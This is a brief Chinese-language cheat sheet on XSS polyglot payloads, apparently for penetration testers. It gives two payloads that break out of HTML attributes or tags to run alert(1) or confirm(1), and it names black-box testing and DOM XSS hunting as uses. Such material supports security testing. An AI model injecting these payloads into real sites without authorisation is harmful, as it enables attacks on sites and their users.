# XSS Polyglot Payload

## 技术说明
Polyglot 指一段 Payload 可在多种上下文触发 XSS。

## Payload
```html
'><svg/onload=alert(1)//'>
```

```html
"><script>confirm(1)</script>
```

## 适用场景
- 黑盒测试
- DOM XSS 挖掘